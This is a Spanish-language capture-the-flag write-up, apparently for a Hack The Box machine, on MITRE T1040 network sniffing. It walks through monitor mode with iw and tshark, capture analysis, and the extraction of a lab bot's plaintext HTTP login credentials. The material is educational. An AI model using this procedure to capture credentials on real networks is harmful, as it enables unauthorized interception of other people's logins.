# 2 · Network Sniffing  (T1040)

!!! info "Terminología: monitoreo, no interceptación"
    Aunque el nombre (de MITRE) sea "Network Sniffing", mecánicamente es **monitoreo pasivo**: el
    modo monitor **solo escucha** el canal. **No** tocamos ni suplantamos ninguna MAC, **no**
    inyectamos nada. "Sniffing" aquí = *oír*, no *interceptar*.

**Objetivo:** obtener credenciales de alguien que use la red (concluimos: `jenny / Fl1ghtDeck2026!`).

## 2.1 · Motivación

Premisas que **sí** teníamos de antemano:

1. **¿Por qué el box da dos interfaces WiFi?** Con `wlan2` ya te mantienes conectado a la red;
   `wlan3` (simulada, libre) sobra para eso. La segunda tarjeta sirve para **escuchar el canal** sin
   perder tu conexión. Por eso la máquina da dos.
2. Estás en el grupo **`wireshark`** y tienes **`sudo`** (+ `tshark` preinstalado) → el box te dio
   los permisos necesarios para capturar tráfico.
3. La red es **WiFi abierta** (sin cifrado): cualquiera en el canal ve el tráfico de todos.
4. No tenemos credenciales del portal, hay que conseguirlas de algún lado.

→ **Hipótesis** (no certeza): *"si alguien más usa esta red abierta, puedo leer lo que manda."*
Monitoreamos justamente para **comprobarlo**.

!!! warning "Lo que averiguamos al analizar la captura (no se sabía antes)"
    - que hay un **bot** que se loguea periódicamente a `portal.international.htb/miles/login.php`, y
    - que lo hace por **HTTP en claro** (sin TLS).

    El *bot + HTTP* es el **hallazgo** del monitoreo, **no** la razón para monitorear.

## 2.2 · Managed vs Monitor

- **Managed** (modo normal): la tarjeta te entrega **solo** las tramas dirigidas a **tu** MAC. Inútil para espiar.
- **Monitor**: la tarjeta te entrega **todas** las tramas del canal, de cualquier emisor. Ese es el punto.

## 2.3 · Procedimiento

**Capturar — `wlan3` en modo monitor**

El modo monitor solo sirve si estás **en el mismo canal** que la red objetivo (si no, no oyes nada):

```bash
iw dev wlan2 info | grep channel      # ¿en qué canal está la red? (lectura: no necesita root)
sudo ip link set wlan3 down
sudo iw dev wlan3 set type monitor
sudo ip link set wlan3 up
sudo iw dev wlan3 set channel <N>     # el mismo canal que wlan2

tshark -i wlan3 -w air.pcap           # captura cruda (unos minutos)
```

??? question "¿Por qué `tshark` y no Wireshark o `tcpdump`? (clic)"
    - **`tcpdump`** → genial para **capturar** (ligero, está en todas partes), pero flojo para
      **analizar**: no diseca bien la capa de aplicación, ni trae jerarquía de protocolos ni los
      filtros de display de Wireshark.
    - **Wireshark** → el mejor analizador… pero es **GUI**: en un box headless / por RDP es incómodo,
      no es scriptable y aquí ni siquiera está instalado.
    - **`tshark`** → es **Wireshark en línea de comandos**: los mismos disectores y filtros potentes
      (`-Y`, `-z`, `-T fields`) pero en terminal → **scriptable, headless, ligero**. Lo mejor de los
      dos. Y el box ya lo trae (+ el grupo `wireshark` te da permiso de captura).

**Analizar el `.pcap` — tres preguntas**

*1) ¿Quién trafica?* (qué estaciones están activas)

```bash
tshark -r air.pcap -q -z endpoints,wlan   # MACs 802.11 activas en el aire
tshark -r air.pcap -q -z conv,ip          # conversaciones IP: quién habla con quién
```

??? note "Output: `endpoints,wlan` — MACs activas (clic)"
    ```text
    IEEE 802.11 Endpoints
                           |  Packets | |  Bytes | | Tx Pkts | | Rx Pkts |
    02:00:00:00:00:00          1422      179130      1385          37
    Broadcast                  1385      177280         0        1385
    02:00:00:00:02:00           181       28439       146          35
    c2:95:6e:e8:cc:83           147       26739        35         112
    02:00:00:00:01:00            81       32466        45          36
    Xensource_60:a3:1e           78       32316        36          42
    ```

    - **`02:00:00:00:00:00`** → 1385 Tx **todas a Broadcast** = las mismas **1385 `wlan.mgt`**
      (beacons) del `io,phs` → es el **AP** emitiendo beacons. El que más "habla", pero **ruido**.
    - **`02:00:00:00:02:00`** → **tu propia `wlan2`** (MAC idéntica a la de tu `ip a`).
    - **`02:00:00:00:01:00`** (81) y **`Xensource_60:a3:1e`** (78) → **otras dos estaciones**; el OUI
      *Xensource* = `00:16:3e` marca un host tipo Xen/LXD.
    - `c2:95:6e:e8:cc:83` (147) → estación con **MAC aleatorizada** (localmente administrada: el
      primer octeto `c2` lleva el bit "local").

??? note "Output: `conv,ip` — conversaciones IP (clic)"
    ```text
    IPv4 Conversations
    10.13.37.182  <->  10.13.37.1     139 frames   26 kB     (dura 139 s)
    10.13.37.132  <->  10.13.37.10     66 frames   31 kB     (empieza a los 24 s)
    ```

    - **`10.13.37.182 <-> 10.13.37.1`** → **tú** (`wlan2` = .182, de tu `ip a`) con el **gateway**
      (.1): **139 tramas** repartidas a lo largo de **139 s**. Es tu propio tráfico.
    - **`10.13.37.132 <-> 10.13.37.10`** → **otro cliente (`.132`, que no eres tú) hablando con
      `.10`**; y **arranca a los 24 s**, no desde el inicio. `.10` es el host del portal (lo confirma
      el `http.host` de más abajo). → **Esta es la conversación que importa.**

*2) ¿Qué protocolos hay?* (la jerarquía lo resume de un vistazo)

```bash
tshark -r air.pcap -q -z io,phs           # protocol hierarchy statistics
```

??? note "Output: `io,phs` — jerarquía de protocolos (clic)"
    ```text
    wlan                       frames:1649
      wlan.mgt                 frames:1385     ← gestión 802.11 (beacons): el 84% del total
      llc                      frames:227
        ip                     frames:205
          udp → dns            frames:96       ← resolución de nombres
          tcp                  frames:109
            http               frames:12       ← ¡HTTP! (sin TLS)
              urlencoded-form  frames:3        ← cuerpos de formulario (aquí van user/pass)
              data-text-lines  frames:6
        arp                    frames:20       ← solo 20 ARP
    ```

    - **`wlan.mgt` = 1385** (de 1649) → los **beacons dominan** la captura, como en cualquier WiFi
      real. Es el ruido que esperabas.
    - **`arp` = 20** → ARP es **escaso** en esta red pequeña: nada de inundación.
    - **`http` = 12**, y dentro **`urlencoded-form` = 3**: **3 envíos de
      formulario** por HTTP. Esos son los logins.

→ El objetivo se concreta: hay **HTTP sin TLS** con **formularios `POST`**.

*3) Momento deductivo: ¿dónde viajan las credenciales?*

!!! question "¿Qué protocolos transportan credenciales en claro?"
    Las credenciales de aplicación viajan **legibles** en protocolos **sin cifrar**: **HTTP**
    (formulario de login / Basic auth), **FTP** (`USER`/`PASS`), **Telnet**, **SMTP/POP3/IMAP** sin
    STARTTLS, **SNMP**, **LDAP**… todo lo que **no** vaya envuelto en TLS.

    Y ya sabemos dos cosas de antes: **la página tiene login** y el portal se sirve por **HTTP** (lo
    vimos en la página de bienvenida). → Lo que buscamos es un **`POST` HTTP** con el formulario.

**Extraer las credenciales**

Ya sabes que hay `POST` por HTTP en claro. Ahora identifica el flujo del login y léelo entero.

*Paso 1 — ¿qué peticiones hubo, y en qué stream?*

Lista las peticiones HTTP, pero añade la columna **`tcp.stream`**: el número con que tshark etiqueta
cada conexión TCP, y el que necesitarás para seguir una.

```bash
tshark -r air.pcap -Y http.request \
       -T fields -e tcp.stream -e ip.src -e ip.dst -e http.request.method -e http.host -e http.request.uri
```
```text
0  10.13.37.182   10.13.37.1    GET   wifi.international.htb    /
1  10.13.37.132   10.13.37.10   POST  portal.international.htb  /miles/login.php
2  10.13.37.132   10.13.37.10   POST  portal.international.htb  /miles/login.php
3  10.13.37.182   10.13.37.1    GET   wifi.international.htb    /
```

- Los streams **1 y 2** son **`POST` de `.132` a `.10`** sobre `/miles/login.php`: esos son los logins.
- Los streams **0 y 3** son **tus** `GET` a la página de bienvenida (`.182`). Nada que ver con las credenciales.
- Los `POST` llegan **sin `GET` previo** del formulario: el cliente postea directo. Pista de que no es
  un navegador (lo confirma el `User-Agent` en el paso siguiente).

→ Vale la pena seguir uno de esos streams de login.

*Paso 2 — seguir el stream y leerlo entero*

Sigue el stream 2 y míralo como texto:

```bash
tshark -r air.pcap -q -z follow,tcp,ascii,2 | head -30
```
```text
Node 0: 10.13.37.132:57896          ← cliente (puerto alto y aleatorio)
Node 1: 10.13.37.10:80              ← servidor (nginx del portal, puerto 80)
211
POST /miles/login.php HTTP/1.1
Host: portal.international.htb
User-Agent: curl/8.5.0              ← el cliente es curl: un script, no un navegador
Content-Length: 39
Content-Type: application/x-www-form-urlencoded

username=jenny&password=Fl1ghtDeck2026!     ← las credenciales, en claro
    1448
HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
...
1da5
<!DOCTYPE html> ...
<title>HTB Airways Miles … Jenny Crawford</title>    ← el portal saluda como Jenny: el login entró
```

En una sola vista tienes las **dos** mitades: el **cuerpo del POST** con `username` y `password`, y la
**respuesta** del servidor que **confirma** que la credencial es válida (te devuelve la página de Jenny
Crawford). No solo capturaste algo que parece una credencial: ves que funciona.

??? note "Leer la salida del follow (los números sueltos)"
    - **`Node 0` / `Node 1`** son los dos extremos. Los distingues por el puerto: `:80` es el servidor;
      el puerto alto y aleatorio (`57896`) es el cliente.
    - **`211` y `1448`** los pone tshark: son los **bytes de cada bloque** de datos. Los del servidor
      van indentados (con un tab) para marcar la dirección.
    - **`1da5` es distinto**: tiene letras, así que es **hexadecimal**, y es parte de la **respuesta
      HTTP**, no una anotación de tshark. Aparece porque la cabecera dice `Transfer-Encoding: chunked`:
      el cuerpo se manda en trozos y cada uno lleva su tamaño en hex delante (`1da5` = 7589 bytes).
    - El `head -30` solo recorta la salida; el HTML es largo.

??? question "Alternativa para scripting: extraer solo el cuerpo del POST"
    Si quieres el dato sin el resto de la conversación (por ejemplo dentro de un script), saca directo
    el cuerpo del POST. tshark lo entrega en **hex**, porque `http.file_data` es un campo de bytes:

    ```bash
    tshark -r air.pcap -Y 'http.request.method == "POST"' -T fields -e http.file_data | head -1 | xxd -r -p
    # username=jenny&password=Fl1ghtDeck2026!
    ```

    - **`head -1`**: hay un POST por cada entrega del bot; con esto decodificas solo uno.
    - **`xxd -r -p`**: convierte el hex de vuelta a texto. `-r` = *reverse* (hex → bytes), `-p` =
      *plain* (tira continua de hex sin offsets), que es justo el formato que suelta tshark.

## 2.4 · Conclusión

**`jenny / Fl1ghtDeck2026!`**: resultó ser usuaria del Control Panel de Craft.

## 2.5 · Rutas alternativas

`bettercap`, `airodump-ng` + `hcxdumptool`, `kismet`. Todas llegan a lo mismo: capturar el login
HTTP del bot. Cambia la *técnica*, no la *conclusión*.

**Siguiente:** [Táctica 3 · Execution](03-exploitation.md): RCE en el portal.
